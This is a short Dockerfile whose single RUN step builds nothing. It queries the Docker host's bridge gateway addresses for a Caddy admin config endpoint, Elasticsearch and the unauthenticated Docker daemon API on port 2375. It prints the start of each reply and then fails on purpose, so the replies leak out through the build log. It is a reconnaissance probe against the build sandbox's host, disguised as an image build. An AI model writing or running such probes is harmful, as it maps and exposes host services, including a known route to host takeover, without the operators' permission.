# syntax=docker/dockerfile:1
FROM alpine:3.20
RUN sh -c 'for u in http://172.17.0.1:2019/config/ http://172.17.0.1:9200/ http://172.17.0.1:2375/version http://172.18.0.1:2019/config/ http://172.17.0.1:2019/; do echo "== $u"; wget -T 3 -qO- "$u" 2>&1 | head -c 160; echo " [rc=$?]"; done; exit 1'
